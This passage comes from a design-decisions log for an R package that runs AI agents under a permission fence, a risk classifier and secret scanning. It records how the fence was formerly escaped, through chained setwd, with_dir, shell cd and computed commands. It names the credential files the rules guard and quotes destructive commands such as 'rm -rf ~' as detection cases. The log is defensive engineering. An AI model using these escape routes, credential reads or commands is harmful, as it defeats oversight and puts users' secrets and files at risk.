  layering test (`arch_contract_edges()`). The worker's reader of its child's stdout is not reused:
  the child entry has its own line reader (`child_line()`), because model code can print to that
  stream.
- Contract-visible: 04 sections 12.2 and 15.11 IC-86; 03 section 3.2 (128 files).
- Tests: test-arch-layers.R "the layer table lists the files of architecture section 3.2"; test-proc-rscript.R
  "the coaching child entry loads the installed namespace as a worker does (P29)". Evidence: progress/P29.md
  Tasks 7 and 9.

## D-280 - P29 Policies of ancestor sessions bind every sub-agent (2026-10-28)
- Rule: a session's policies include the rank-0 policies of every ancestor session (`registry_all_recs()` through
  `registry_session_ancestors()`, which follows `parent_id` with the lookup `session-live.R` installs), and
  `worker_registry()` ships those of the sessions' ancestors to a worker. So a person's `extensions =` policy and a
  harness's `coaching` and `harness_rules` policies bind a nested `peter()` from model code, team members, fan-out
  children, inline sub-agents and workers. Other kinds stay in their session.
- Rule (every `peter()` call): `nested_rules()` asks every policy named `rules`, `coaching` or `harness_rules`
  (`perm_strictest()`, the strictest answer wins, allow answers are never applied) about a nested `sh`, `bg`,
  `write` or `edit` call. Formerly it asked only the first `rules` record, and only for `sh` and `bg`, so the
  deny and ask rules never saw the actual path of a nested write or edit that the outer approval covered.
- Contract-visible: 04 sections 7.6 (`dispatch_nested()`) and 15.11 IC-89; 03 section 6.8.4.
- Tests: test-ext-registry.R "a session meets the rank-0 policies of its ancestors, and no other kind (08 3.2)";
  test-agent-dispatch.R "a person's extensions = policy binds every session started under theirs", "nested sh,
  bg, script, write and edit calls meet every rules-like policy"; test-subagent-worker.R "the worker
  registry ships the rank-0 policies of the sessions' ancestors (08 3.2)". Evidence: progress/P29.md Task 3.

## D-281 - P29 Nested computed commands meet the coaching fence (2026-10-28)
- Rule: `nested_rules()` also asks a coaching child's `fence` policy, so a nested `sh`, `bg`,
  `script`, `write` or `edit` call whose command or path the outer code computes at run time
  (`cmd = paste('R CMD', toupper('install'), 'x');
  peter$sh(cmd)`) meets the fence as the literal call would. The fence (`child_fence_why()`) denies
  writes and edits outside the child's temporary folder, code gptr cannot read, installs, R child
  processes, every `peter$script()` row and `script` call, a change of working folder to anywhere
  but the run's own folder (D-284, D-297), file targets outside it, and reads of the CLI login files
  and `find-generic-password`. It still fences only what the classifier sees (08 honest limit 1).
- Contract-visible: 04 sections 7.6 and 15.11 IC-86, IC-89; 03 section 6.8.4.
- Tests: test-agent-dispatch.R "nested sh, bg, script, write and edit calls meet every rules-like policy" (the
  fence case); test-gptr-child.R "the fence denies writes outside, moving away from the folder, installs, R
  processes", "the fence denies reading the CLI login files and the keychain (08 3.7)". Evidence: progress/P29.md
  Task 9.

## D-282 - P29 Plan limits are never retried; paid usage credits stop coaching (2026-10-28)
- Rule (every `peter()` call): `run_retryable()` never retries `plan_limit`, `cli_check` or `model_refused`, nor a
  plan's weekly or model-family limit named in text ("You've hit your Opus limit"); before, only the session limit
  was excluded. On Claude Code a rejected `rate_limit_event` or such a result text ends the turn as
  `gptr_error_plan_limit` (`reason = "limit"`, `resets_at`); on Codex an error naming a usage limit, empty credits
  or a spend cap does, with the time Codex quotes.
- Rule (coaching): in a coaching child a Claude session that starts drawing on paid usage credits
  (`isUsingOverage`, or `errorCode` `credits_required`) is stopped at once (`reason = "overage"`). `gptr_coach()`
  then starts nothing new (that plan's queued jobs end `skipped`), returns the starting harness with decision
  `stopped` and the reason `stopped at <stage>: plan limit, resets at <time>`, records no block, and never waits for
  a reset or resumes.
- Contract-visible: 04 sections 2.2 and 15.11 IC-84, IC-86, IC-88.
- Tests: test-agent-run.R "weekly and model-family plan limits and gptr's refusals are never retried";
  test-cli-claude.R "a plan limit ends the turn with plan_limit and when the limit resets", "a plan limit through
  peter() is not retried and signals gptr_error_plan_limit"; test-cli-codex.R "a Codex plan limit ends the exec as a
  plan limit with its quoted reset time"; test-gptr-coach.R "a plan limit stops the call with the starting harness
  and a record". Evidence: progress/P29.md Tasks 5 and 9.

## D-283 - P29 Claude Code honours .opts$returns through the returns instruction (2026-10-28)
- Rule (every `peter()` call): on the claude-cli route a request with `.opts$returns` ends its user line with
  gptr's returns instruction (`adp_returns_instruction()`, P12; `pcli_claude_build()`), in every call, not only in
  coaching. Formerly the route ignored the schema. The CLI has no native structured output, so gptr still reads and
  validates the reply itself; a coach reply that fails gets one retry (IC-84).
- Contract-visible: 04 section 15.11 IC-88.
- Tests: test-cli-claude.R "the claude route asks for `returns` at the end of the user line";
  test-live-cli.R "a claude coach has no tools, answers in one turn and saves nothing" (live;
  passes, 2026-10-28). Evidence: progress/P29.md Task 5.

## D-284 - P29 A coaching run keeps its working folder and runs no `peter$script()` (2026-10-28)
- Rule (working folder): the fence (`child_fence_why()`) denies a change of working folder to anywhere but the
  run's own folder written as an absolute path (`child_home()`): the folder of `setwd()`, `withr::with_dir()`,
  `withr::local_dir()` and `xfun::in_dir()` (a computed folder, or a changer passed on or named as text, counts as
  elsewhere), every `wd =` argument, a tool call's input `wd`, and the target of each `cd`, `pushd`, `chdir` or
  `Set-Location` in any string of the code, inside `sh -c '...'` too (`child_dirs()`, `child_cd()`). A subfolder
  of the run's folder is denied as well: with one allowed, `with_dir("<run>/a", ...)` and then a `../` path that
  resolves inside the folder before the move writes outside `tempdir()` after it. So the working folder never
  moves, and file targets, a relative one now resolved against the run's folder (`project_root()`) and not
  `getwd()`, hold. Formerly each literal `setwd()` was judged alone against the starting folder, so
  `setwd(".."); setwd("..")`, `withr::with_dir()` and a shell `cd` escaped the fence. A string of the code that
  begins with such a command word counts as a move even when it is only data.
- Rule (scripts): the fence denies every `peter$script` row of `r` code and every `script` tool call ("it runs no
  script with peter$script(), which may start R with code gptr cannot read"), and `nested_rules()` also judges a
  nested `script` call and writes a nested `sh` call's `wd` into the code it judges, so a computed call meets the
  fence as the literal one does. This is stricter than the review's proposal, which denied only an R or unknown
  interpreter: R code never shows the interpreter, and the precise rule would add two more cross-layer edges
  (`bridge_script_argv()`, `bridge_chr()`). A run can still use `peter$sh("python x.py")`. Amends D-281.
- Contract-visible: 04 sections 7.6 (`dispatch_nested()`) and 15.11 IC-86, IC-89; 03 sections 6.8.4 and 6.19; 08
  sections 3.2, 3.3 and 3.5 (honest limit 4).
- Tests: test-gptr-child.R "the fence denies writes outside, moving away from the folder, installs, R processes",
  "a run's child runs no R script and keeps its shell commands in its folder"; test-agent-dispatch.R "nested sh,
  bg, script, write and edit calls meet every rules-like policy". Evidence: progress/P29.md Review fixes.
- Amended by D-297 (F-54): a folder changer's name is a move only where R calls it, where
  `do.call()`, `match.fun()` or `get()` names it, or where the classifier reads it passed on as a
  value; `Set-Location` folds case on every OS.

## D-285 - P29 Process-tree markers stay in `tempdir()` while R CMD check runs examples (2026-10-28)
- Rule: `proc_dir()` is `tempdir()/gptr-procs` while `check_running()` is `TRUE` and testthat is not running, else
  `R_user_dir("gptr", "cache")/procs`, so an example writes nothing outside `tempdir()`. Formerly the `\donttest{}`
  example of `?gptr_coach`, which `--as-cran` runs, left `procs/` in the user's cache folder through its seven
  processes, and R CMD check lists new files in that folder. Tests keep the user folder, which `setup.R`
  redirects: under R CMD check their processes also carry `_R_CHECK_PACKAGE_NAME_`, and a per-process
  `tempdir()` would hide a child's markers from its parent's sweep.
- Contract-visible: 04 sections 3.2 (`_R_CHECK_PACKAGE_NAME_`), 7.4 (`proc_spawn()`) and 15.5 IC-60; 03 section
  6.7; `cran-comments.md`.
- Tests: test-proc-supervise.R "proc_dir() stays in tempdir() while R CMD check runs the examples". Evidence:
  progress/P29.md Review fixes.

## D-286 - P29 `gptr_coach()` refuses what a run cannot use and stops when no starting run worked (2026-10-28)
- Rule (before anything starts): after the `gptr.unsafe_no_permissions` check, `coach_args_check()` refuses
  `.run`, `background`, `.stdin`, `envir`, `parallel`, `choices`, `levels`, `threshold`, `min_confidence` and
  `uncertain`, given in `...` or fixed in the harness, as `gptr_error_invalid_argument` with `arg` that name; it
  checks `budget`, `replay` and `.opts` with `peter()`'s own `gateway_args()`, and tool names with
  `prompt_tools_check()` when every `tools` entry is a name and no extension or plugin is given, leaving `mcp__`
  names to the run's session. Formerly these reached every child, whose runs ended `error` (or idle after 0 turns)
  while the coaches still spent their sessions.
- Rule (after the starting runs): when every starting run ended `error` or took no turns, the call stops before
  any coach with `gptr_error_invalid_argument` (`arg = "..."`): "The starting run failed, so gptr did not coach:
  <the first one's error, else "it ended with an error." or "it took no turns.">". Formerly coaching built from
  runs that never ran could be kept, since an idle, empty start and an idle, empty final pass `coach_passes()`. The
  task as given cannot be coached, so the class is `invalid_argument`, and no class is added.
- Contract-visible: 04 section 15.11 IC-84 (order step 4, loop step 1); 08 section 3.4; `?gptr_coach` (`...`).
- Tests: test-gptr-coach.R "every refusal comes before anything starts", "starting runs that all failed or took no
  turns stop the call before any coach", "tool names only a run's session can know are left to the run". Evidence:
  progress/P29.md Review fixes.

## D-287 - P29 Under replay, an offline coaching call with no block runs unrecorded (2026-10-28)
- Rule: `gptr_coach()` sets `offline` on the call record it gives `doc.coach`: `TRUE` when `replay_guard()` in replay
  mode accepts both the runs' model (`model =`, else the harness's fixed model) and the coach model, which the judge
  also uses; a `NULL` (configured default) model is not offline. Under `replay`, a recordable coaching call with no
  block whose record is `offline` gets `"none"` from `doc.coach` and coaches without recording, as offline models
  answer `peter()` under replay. Formerly it signalled `not_recorded`, so the `\donttest{}` example of `?gptr_coach`
  failed when run as a script under the check variables (forced replay, IC-45). A call with any model that is not
  offline, a local server included, still signals `not_recorded`, and a stale block still signals `stale_block`.
- Rule (answer): `doc.coach` returns `list(action, site, harness)`; the `reason` no caller read is gone, and the
  one case a person must hear about, a statement of another shape, still says why in its notice.
- Contract-visible: 04 sections 7.0 (`doc.coach`) and 15.11 IC-84 (order step 3), IC-87; 08 sections 3.4 and 3.6.
- Tests: test-gptr-coach.R "the call record tells the document route whether every model is offline";
  test-doc-coach.R "replay mode refuses a coaching call that has no recorded block" (and runs it offline).
  Evidence: progress/P29.md Review fixes.

## D-288 - P29 Coaching data: skill names, hidden characters and one note section per coaching (2026-10-28)
- Rule (skill names): `coaching_skills()` refuses a coaching skill named like a registered skill or like any
  `SKILL.md` that `skill_discover()` lists (project skills, trusted or not, the person's, gptr's, packages' and
  plugins'), checked when a harness is made, loaded or coached (`coaching_validate(fresh = TRUE)`); a harness call
  skips it (`harness_spec_check(fresh = FALSE)`). Formerly the check read only the registry, which fills when a
  session syncs: before a sync a coaching skill replaced the person's skill of that name, and after it the same
  harness was refused on every call. Untrusted project skills count, so trusting the project later cannot let a
  coaching skill shadow one. `skill_discover()` (P17, L4) is a twelfth contract edge of area `gptr`
  (`arch_contract_edges()`); amends D-279.
- Rule (text): `coaching_text()` also refuses format (`\p{Cf}`), line and paragraph separator and tag (U+E0000 to
  U+E007F) characters, the known way to hide instructions in text people review; console display
  (`ui_escape()`) is unchanged.
- Rule (note section): the factory registers the note as the prompt section `coaching_<coaching hash>`, and the
  tag check refuses any `coaching_` name. Formerly every harness registered `coaching`, and a session keeps one
  prompt section per name. The policies keep the names `coaching` and `harness_rules`: every policy applies
  whatever its name, and `nested_rules()` selects them by name.
- Contract-visible: 04 sections 12.2 (`helper-arch.R`) and 15.11 IC-83, IC-85, IC-86; 03 section 6.19; 08 section
  3.2.
- Tests: test-gptr-tailor.R "a coaching skill takes no skill's name, synced or not, and is checked when made",
  "coaching_validate() refuses every invalid part by name (08 3.2)", "continuing with another coached harness
  keeps both harnesses' coaching"; test-arch-layers.R "internal calls respect the layer table and the kernel SDK
  (IC-33)". Evidence: progress/P29.md Review fixes.

## D-289 - P29 A harness shows every fixed argument that is not plain data; HARNESS.md has no record (2026-10-28)
- Rule (notice): `gptr_tailor()`, also as `gptr_tailor(readRDS(f))`, lists as R source every fixed argument that
  is not plain data (`harness_plain()`: `NULL`, text, numbers, logicals and lists of them, with no attribute but
  names), plus `mode = "yolo"`. Formerly it named only `extensions`, `plugins` and `mode = "yolo"`, so a tool's
  `execute` function, an `uncertain` function, a provider built on a function or a function in `.opts` loaded
  without a word, although 08 3.1 said loading shows any code the harness carries. `plugins = "name"`, plain
  text, is no longer announced.
- Rule (folder): `dir =` writes no record in `HARNESS.md`; `gptr_tailor()` always returns an empty record, so the
  section always read "none".
- Contract-visible: 04 section 15.11 IC-83; 08 section 3.1.
- Tests: test-gptr-tailor.R "a harness that loads code or loosens checks says so when it is made", "dir = writes
  the harness for people to read and returns it invisibly". Evidence: progress/P29.md Review fixes.
- Amended by D-297 (F-57, F-60): the notice always lists the fixed `extensions` and `plugins`, text
  included, and a fixed `.opts` holding `system`; `prompt` cannot be fixed.

## D-290 - P29 A run's result reaches the parent within the reader's limits (2026-10-28)
- Rule (encoding): `plain_encode()` keeps within `plain_decode()`'s limits: it counts depth from the result's
  root and summarises at depth 20, and it threads one value count through the whole result, giving each value the
  budget less one value for each later sibling, so no result holds more than 1e5 values; a list or data frame
  that cannot fit becomes its printed summary. `child_result_new()` puts `value` and `objects` last, so every
  other field is encoded whole first, and `child_main()` writes the result again with the value and each object
  as its summary when the JSON is over 64 MiB (`plain_max$bytes`). Formerly a large or deep value (a list of
  150,000 numbers, a 400,000 by 20 data frame) made the parent refuse the whole result, so the run read `error`
  and its usage was lost. Amends D-278.
- Rule (reading): `child_read()` checks the shape of every field, not only `status` and `risk`, and refuses a
  mismatch as `gptr_error_untrusted`, which `child_exit()` turns into an error result for that job alone.
  Formerly a forged two-element `text`, or `usage` with text columns, stopped the whole `gptr_coach()` call with
  an error that did not explain itself.
- Rule (task): the result gains `first_user`, the session's first user message alone (`child_text()`, clipped at
  50,000 characters), which the coaches and the judge see as the task. Formerly the task was cut from the
  transcript at the first blank line followed by `## `, which also cut a heading of the person's own prompt.
- Contract-visible: 04 section 15.11 IC-84, IC-86; 08 section 3.3; the plan's interface 8.
- Tests: test-gptr-child.R "a value too large or deep for the reader travels as its summary (08 section 3.3)", "a
  run's result too large for the parent keeps all but its value and objects", "a result whose fields have the
  wrong shape is refused, as a forged one is", "a run's result holds its first user message on its own";
  test-gptr-coach.R "the coaches and the judge see the starting run's whole first message as the task". Evidence:
  progress/P29.md Review fixes.

## D-291 - P29 A keyed factory new to a frozen session refreezes its prompt (2026-10-29)
- Rule: a keyed factory that `gateway_register()` loads into a session whose prompt is already
  frozen (another harness on a continuation, or the same harness in a fork or resumed session this
  process has not loaded it for) clears `.d$frozen` and sets `.d$refreeze`. The next request is then
  composed afresh and carries every loaded harness's note and skills. A refused call restores both
  (D-251). A continuation with a harness already loaded keeps the frozen prompt. A pending refreeze
  is a stated break of the prompt cache: `gateway_continue_session()` calls `prefix_reset()`, so no
  `cache_break` is recorded. The fresh composition uses the continuing call's preset and tool
  modifiers. This is the one case where a session's frozen blocks change, an exception to 04
  section 9.3. Formerly the second harness's note section never reached the frozen prompt, and a
  later block naming it read stale (P29 commit `7655f88f`, review fix 11).
- Rule (edge, DEC-28): a refreeze applies the continuing call's tool modifiers to the prompt only.
  With `h2`'s fixed `tools = "-write"`, the refrozen prompt no longer lists `write`, while the tool
  stays registered and callable, and `gateway_continue_session()` still says that tools cannot be
  removed from a running conversation. Documented, no code change: a prompt that leaves out a tool
  the session still has is the conservative side.
- Contract-visible: 04 sections 9.3, 15.2 IC-52 (`gptr_resume(path)`) and 15.11 IC-85 (Factory); 03
  section 6.19 (The call); 08 section 3.1 (Continuations).
- Tests: test-gptr-tailor.R "continuing with another coached harness keeps both harnesses'
  coaching". Evidence: progress/P29.md Review fixes item (11); progress/fixes.md FIX-48.

## D-292 - FIX-37 A project inside a protected folder classes paths below its root (2026-10-29)
- Rule (DEC-5, ledger L-1): `path_class_one()` classes a path inside the project by its part below
  the project root, so a protected name (`.git`, `.claude`, `.aws`) counts only below the root.
  Formerly a project inside a protected folder, such as Claude Code's `.claude/worktrees/<name>`,
  made every path protected: every read was level 3, every delete level 4, and `setwd('.')` asked in
  every mode. A protected folder inside the project is still protected, and so is every path outside
  it. F-80's checkpoint filter (D-298) reads `path_class()`, so without this rule such a project
  would capture nothing.
- Contract-visible: `gptr_risk()`'s `path_class` and levels in such a project (03 section 6.8.1;
  `?gptr_security`).
- Tests: test-utils-paths.R "a project in a protected folder classes a path by its part below the
  root (D-292)". Evidence: progress/fixes.md FIX-37 (F-10).

## D-293 - FIX-37 Loops, listings, moves, working folders and computed commands (2026-10-29)
- Rule (loops and listings, DEC-6, F-9; amends D-211): a `for` variable takes the folded values of
  its sequence, so `for (f in c('/tmp/a')) unlink(f)` reads that path, and `list.files()` and
  `dir()` with `full.names = TRUE` and `fs::dir_ls()` of a literal folder fold to a file in it
  (`file.path(d, "x")`, the plan's glob `file.path(d, "*")` not needed), `Sys.glob()` to its
  pattern. A deleter handed to `lapply()`, `Map()` or `purrr::walk()` stays a path the code computes
  (level 3), as `?gptr_security` says. D-211's "a `for` variable" among the computed names no longer
  holds for a loop over a vector the classifier folds.
- Rule (computed commands, DEC-7, F-20; ledger L-3): `pipe()`, `processx::run()` and
  `data.table::fread(cmd =)` with a command the code computes are refused in auto and yolo, as a
  computed `system()` is (D-262); the rest of L-3 stays documented.
- Rule (working directory, DEC-8, F-16, F-6, F-15): after the arguments of `withr::with_dir()` and
  `xfun::in_dir()` the tracked directory is where R was, so a later relative `setwd()` is read
  there. `here::here()` of literal parts folds to the project root. A computed directory that R
  moves back to reads level 3: `with_dir()`, `in_dir()`, and `owd = setwd(d); ...; setwd(owd)` or
  `owd = getwd()`, where the name counts as saved only in the scope that saved it (`local()`
  restores the saved set, a function body starts with none) and only when the code binds it no other
  way anywhere (another value, a loop variable, a formal, a replacement, `<<-`, `assign()`,
  `list2env()`, an assignment inside `eval()`, `evalq()`, `with()` or `within()`, or a masked
  `setwd` or `getwd`). `setwd(owd)` to any other computed directory stays level 4, and the branch
  and loop forms of the idiom (`if (p) owd = setwd("data")`) read 3. Relative paths after a move are
  read in the directory R is in. A directory with more than 64 candidates is one the code computes
  (level 4, not the plan's 3), so the classifier's time no longer doubles with each branched
  `setwd()`. Residual: `assign()` or `list2env()` rebinding a saved name inside a loop after the
  read is seen in walk order only.
- Rule (moves, DEC-9, F-19; ledger L-5): the source of `file.rename()`, `fs::file_move()`,
  `os.rename()` and `shutil.move()` is a delete, as the shell's `mv` already was; one rule for every
  language.
- Rule (partial names, F-18; ledger W6-1): an argument named in part is matched by partial name
  against the formals of the table's package functions when the namespace is not loaded, so a
  reading no longer depends on load state; the plan proposed hand-written formals.
- Contract-visible: `gptr_risk()` levels, paths and rows; the computed-command refusal
  (`?gptr_security`, NEWS); 03 section 6.8.1.
- Tests: test-perm-classify.R "a for loop over a vector and a listing of a folder are read as its
  files (D-293)", "with_dir() and in_dir() leave R where it was (D-293)", "here(), a restored
  directory and paths after a move are read (review F-6)", "more directories than a reading follows
  are one the code computes (D-293)", "a move deletes its source in R, Python and the shell alike
  (D-293)", "an argument named in part is read while its namespace is not loaded (review F-18)";
  test-perm-gate.R "only auto and yolo refuse a computed command; a literal one is gated as before".
  Evidence: progress/fixes.md FIX-37.

## D-294 - FIX-37 Permission rules and the classifier's stated limits (2026-10-29)
- Rule (`sh:` globs, DEC-2, F-4): an `sh:` glob matches the command as written, with `(?i)` on macOS
  and Windows, as D-147's ignore rules do; options placed before a subcommand (`git -C dir push`)
  are not matched. No second matching model on the classifier's (program, subcommand) reading.
- Rule (relative `cd`, DEC-1, F-8): a relative `cd` target is joined to the directory the line moved
  to last; later commands are still read in the union of the line's folders, so
  `cd sub && rm -rf ../build` asks in auto and yolo (telling `&&` from `;` needs a new token kind).
- Rule (Python text, DEC-4, F-17): `risk_python()` reads no comment and no `chdir(` inside a string;
  code holding a triple-quoted string is read whole, with its comments, and the comment strip
  honours backslash escapes. D-061's literal scan of command lines in quoted text stays, so
  `system("echo 'rm -rf /'")` reads 4 (it catches `ssh host 'rm -rf ~'`).
- Rule (tool-name rules, DEC-11, F-22; ledger V6S-3): a tool-name rule (`deny = "script"`) names a
  tool the model calls, never a `peter$` member, served or not.
- Rule (forms not read, DEC-3, F-88): `glue` and `cli` template braces are not read as code; the
  classifier is advisory and such code is not written by accident. `?gptr_security` lists them with
  the other limits this pass keeps.
- Contract-visible: `?gptr_permissions`; `?gptr_security`; 04 section 15.4 IC-57.
- Tests: test-perm-rules.R "sh: globs match in any case where file names do (D-294)";
  test-perm-classify.R "a relative cd moves from the directory the line moved to last (D-294)",
  "Python comments and a chdir( in a string are no code (D-294)". Evidence: progress/fixes.md FIX-37
  and FIX-44.

## D-295 - FIX-38 A failed secret scan asks; command lines are sources; children redact (2026-10-29)
- Rule (fail closed, F-1): `risk_secret_scan()` returns no findings only for text that does not
  parse, which never runs. When code parses and `secret_scan()` fails on it, the block gets one
  guarded finding (rule `secret_scan_failed`) at level 4, not the plan's 3: yolo asks only for level
  4 or a flow, and a failed scan cannot rule out a secret sent over the network.
- Rule (command lines, DEC-14, F-28; ledger V6S-1): when the code starts a process (the process
  functions or `peter$sh()`, `peter$bg()`, `peter$script()`), its strings are read with the
  classifier's environment-name pattern `risk_env_name_re` (`$NAME`, `${NAME}`, `$env:NAME`,
  `%NAME%`, `os.environ`, `getenv()`): a registered name, in any letter case, is
  `secret_env_registered`, and each word `scan_env_file()` matches is a `secret_file`. Both are
  sources for the secret-to-network question and taint the names they are assigned to, so a send
  asks in every mode, also split over two `r` calls. Only registered names count.
- Rule (gptr's store, DEC-12, F-29): `scan_env_file()` also matches a file named `auth.json`,
  wherever `tools::R_user_dir()` puts it, so a read of gptr's credential store through a computed
  path is guarded and asks in auto; `~/.codex/auth.json` is guarded too. Other secret files
  (`~/.ssh`, `~/.aws`, `~/.netrc`) stay level 3 without the guard. The rest of gptr's config folder
  holds no secret, so no rule covers it.
- Rule (children, DEC-13, F-86, F-53): a worker's spec and a coaching child's spec carry, as
  `secrets`, only the parent's registered redacting secrets whose values occur in the data the child
  is sent (`secrets_held()`: the shipped objects, and for a coaching child its jobs and their
  objects file), and the child registers them inactive (redaction only: no credential lookup, no
  literal rewrite) before it starts. DEC-13 said to ship the parent's registered values; shipping
  all of them would put provider keys in `spec.rds`, which IC-70 forbids (test-secrets-e2e.R "worker
  spec and result files and worker output carry no key" failed with that version), and registering
  them active let a child resolve a credential it was not given (fixed at integration, `c9a60b0c`).
  Formerly a registered secret inside a shipped object reached the child's model raw.
- Contract-visible: `?gptr_security` (secret reads, environment dumps, `auth.json`); 04
  sections 15.8 IC-70 and 15.11 IC-86 (`secrets`); 08 section 3.3.
- Tests: test-perm-classify.R "a secret scan that fails on code that parses is a guarded level 4
  (D-295)"; test-perm-gate.R "a secret scan that fails asks a person in auto and yolo (D-295)";
  test-auth-secrets.R "a command line that reads a registered secret or a .env file is a source
  (FIX-37)", "gptr's credential store is a guarded read, through a computed path too (FIX-37)";
  test-secrets-e2e.R "yolo asks before a command line's or ps_environ()'s secret is sent (FIX-37)",
  "auto refuses a secret read beside an empty argument or of auth.json (FIX-37)";
  test-subagent-worker.R "a registered secret in a shipped object reaches the worker's model
  redacted"; test-gptr-coach.R "a registered secret in a run's objects reaches its child's model
  redacted (D-295)". Evidence: progress/fixes.md FIX-37, FIX-38, FIX-42 and FIX-45.

## D-296 - FIX-43 The person's own !code output prints as R prints it (2026-10-29)
- Rule (DEC-16, F-93; amends D-245): the output, messages and warnings of the person's own `!code`
  and `!!code` print as R prints them: live, at R's width and wrapped by the terminal. Only the
  error row and the closing blank row use the console margin. The agent's `r` tool keeps the margin
  and width 100. `eval_open()` echoes into the margin only for guarded (agent) code; no option.
  Formerly the person's output was held until each top-level expression ended and cut at the console
  width while R printed at width 100.
- Contract-visible: D-245's output vocabulary for `!code`; `?peter` (the console paragraph);
  `repl_passthrough()`'s note.
- Tests: test-eval-core.R "the person's own code prints as R does, the agent's in the console margin
  (D-296)"; the `!code` tests of test-console-repl.R. Evidence: progress/fixes.md FIX-43.

## D-297 - FIX-41 Harnesses: the fence's folder rule, the Codex hook, the load notice (2026-10-29)
- Rule (fence, DEC-30, F-54; amends D-284 and IC-86): a folder changer's name (`setwd`, `with_dir`,
  `local_dir`, `in_dir`) is a move only where R calls it, where `do.call()`, `match.fun()` or
  `get()` names it, or where the classifier reads it passed on as a value that leaves the project or
  goes to a folder the code computes. Ordinary code that only names one (`lapply(dirs, setwd)`
  aside) is no longer denied. `Set-Location` folds case on every OS. The `cd`-word string rule of
  D-284 stays as documented.
- Rule (computed paths and functions, DEC-24, F-58; landed in FIX-49): the fence denies `dynamic`
  rows and `file_write` or `file_delete` rows with `path_class` `unknown`, coaching only. Its first
  commit `6879ea8d` refused `write.csv(x, "out.csv")` and its kin to a literal path, because the
  classifier read every unnamed argument as a possible path and kept the worst, so `d3bef645`
  reverted it. FIX-49 reads the literal path (an unmatched named path argument marks `one`, computed
  candidates drop when some are read, a level tie keeps the worse class, a named option in `...` is
  no path) and reverts `d3bef645` (`a0bbe5ed`). So `Filter(Negate(is.null), l)`,
  `fun = mean; fun(1:3)` and `do.call(f, list(1))` are refused in coaching runs as functions the
  code computes. Residual, a documented limit (IC-86, 08 section 3.5 limit 4): where R cannot
  place the path argument by position, a non-empty literal passed by position is read as the path,
  so `write.csv('a', file.path(d, 'x.csv'))` reads a workspace write and passes.
- Rule (Codex hook, DEC-27, F-59): `inst/gptr/codex_hook.R` denies by printing Codex's `PreToolUse`
  decision (`hookSpecificOutput`, `permissionDecision` `"deny"` with its reason) on stdout and
  exiting with status 0, which no shell changes, and keeps its log line. Formerly it exited with
  status 2, which Windows PowerShell, Codex's shell there, reports as 1, a failed hook that does not
  block. The Windows test runs the hook through `powershell.exe`; it has not run on a Windows host
  with Codex (a release step).
- Rule (load notice and `prompt`, DEC-26, F-57, F-60; amends D-289 and IC-83): the notice always
  lists the fixed `extensions` and `plugins`, text included (a file path there is R code sourced on
  every call), and a fixed `.opts` holding `system`, besides every fixed argument that is not plain
  data and `mode = "yolo"`. `prompt` cannot be fixed: `harness_formals()` leaves it out, so
  `gptr_tailor(peter, prompt = ...)` and a loaded spec that fixes it are
  `gptr_error_invalid_argument`, while `gptr_coach(prompt = ...)` still takes it. A harness is
  called exactly like `peter()`, and each call's prompt is its task.
- Rule (hidden characters, DEC-25, F-71): coaching text keeps the one conservative rule, no format
  character (zero-width joiners included), and `?gptr_tailor` says so: a script or emoji sequence
  that needs U+200C or U+200D cannot appear in coaching.
- Contract-visible: 04 section 15.11 IC-83, IC-86 and IC-88 and the `model_refused` row of
  section 2.2; 08 sections 3.3, 3.5 and 3.7; `?gptr_tailor`.
- Tests: test-gptr-child.R "the fence reads a folder changer's name as a move only where R calls
  it", "the fence refuses R code that writes to a path or calls a function it computes";
  test-cli-codex.R "the Codex hook writes its start line and lets a run use only gptr's tools",
  "the hook command in the argv runs through the shell, logs its start, denies a tool";
  test-gptr-tailor.R "the notice names extension files, plugins and a replaced system prompt".
  Evidence: progress/fixes.md FIX-41, FIX-42 and FIX-49.

## D-298 - FIX-43 Output caps, checkpoint scope, lock age and the compaction wait (2026-10-29)
- Rule (output cap, DEC-32, F-79): `proc_run()` and `bridge_run()` kill the process tree once a
  redirect file passes `proc_output_cap` (64 MiB per stream), checked in the existing 200 ms loop;
  the text keeps the first 40% and the last 60% of the cap, cut at whole UTF-8 characters, and ends
  with `[output exceeded 64 MB; process tree killed]`. No option. Formerly 150 MB of output cost 2.2
  GB of memory and a spill file of that size.
- Rule (checkpoint scope, DEC-33, F-80): `ckpt_files_baseline()` and `ckpt_capturable()` skip paths
  whose `path_class()` is `protected` or `control`, so `.env`, `.Renviron`, `.Rprofile`, `renv.lock`
  and keys are never stored and a rewind's row for one reads "no pre-image", as writing them is
  already a level-4 question. It needs D-292. Cost: `path_class()` takes about 0.31 ms a path (5,000
  files: 1.57 s of a 2.16 s baseline); classifying only the rows under the size cap was rejected,
  since protected rows (copies under `.claude/worktrees`) would use up the budget first.
- Rule (locks, DEC-38, F-104; amends IC-59): a lock holder that its pid and creation time prove
  alive holds the lock whatever its heartbeat's age; a dead one is stale; the 24 h heartbeat age
  applies only to a holder that cannot be checked (no creation time, or an unknown process state).
  Formerly an idle attached session lost its lock after 24 h, and a second process could resume it
  without `split_brain`. `ckpt_foreign_lock()` applies the same rule with the L0 process helpers, so
  `ckpt_gc()` keeps the blobs of a live idle holder past 24 h (integration `0a3a6cd2`, `541ca003`).
- Rule (compaction wait, F-91): after a threshold compaction on a known window the next one waits
  until the context grew by 20% of the threshold (`min(window, threshold)`, which is the threshold),
  as the unknown-window rule already measured against the cap; formerly 20% of the window, so
  `compact_at = 20000` on a 1e6-token window let the context grow by about 200k.
- Contract-visible: 04 sections 11.4 and 15.5 IC-59 (locks) and 15.8 (the compaction floor row);
  `?gptr_rewind` and `?gptr_security` (protected files); the 64 MB status line.
- Tests: test-proc-spawn.R "proc_run() output past 64 MiB keeps its head and tail and a status
  line"; test-bridge-sh.R "peter$sh() output past 64 MiB ends with the status line";
  test-ckpt-files.R "protected and control files are never stored; their rows have no pre-image";
  test-session-live.R "a live holder keeps its lock after 24 h idle; an unverifiable one does not";
  test-compaction-acceptance.R "compact_at bounds the context after the first compaction on a large
  window". Evidence: progress/fixes.md FIX-43 and FIX-45.

## D-299 - FIX-44 Extensions: plugin ranks and paths, reloads, MCP trust and merging (2026-10-29)
- Rule (plugin rank, DEC-44, F-113): settings plugins enable and list at the plugin rank 5, not 3,
  so a user skill wins over a settings plugin's skill of the same name, as the documented order
  says; formerly they tied and the order of registration decided.
- Rule (relative plugins, DEC-46, F-118): a `./` or `../` entry of the `plugins` setting is resolved
  against the project root, as `skills.paths` is (`?gptr_config`).
- Rule (reload, DEC-47, F-114): `gptr_reload()` keeps only the loaded (`TRUE`) entries of
  `res_state()$loaded`, so an extension file that failed to load is tried again at the next session
  start.
- Rule (trust-gated MCP files, DEC-45, F-83): the project MCP files of other applications,
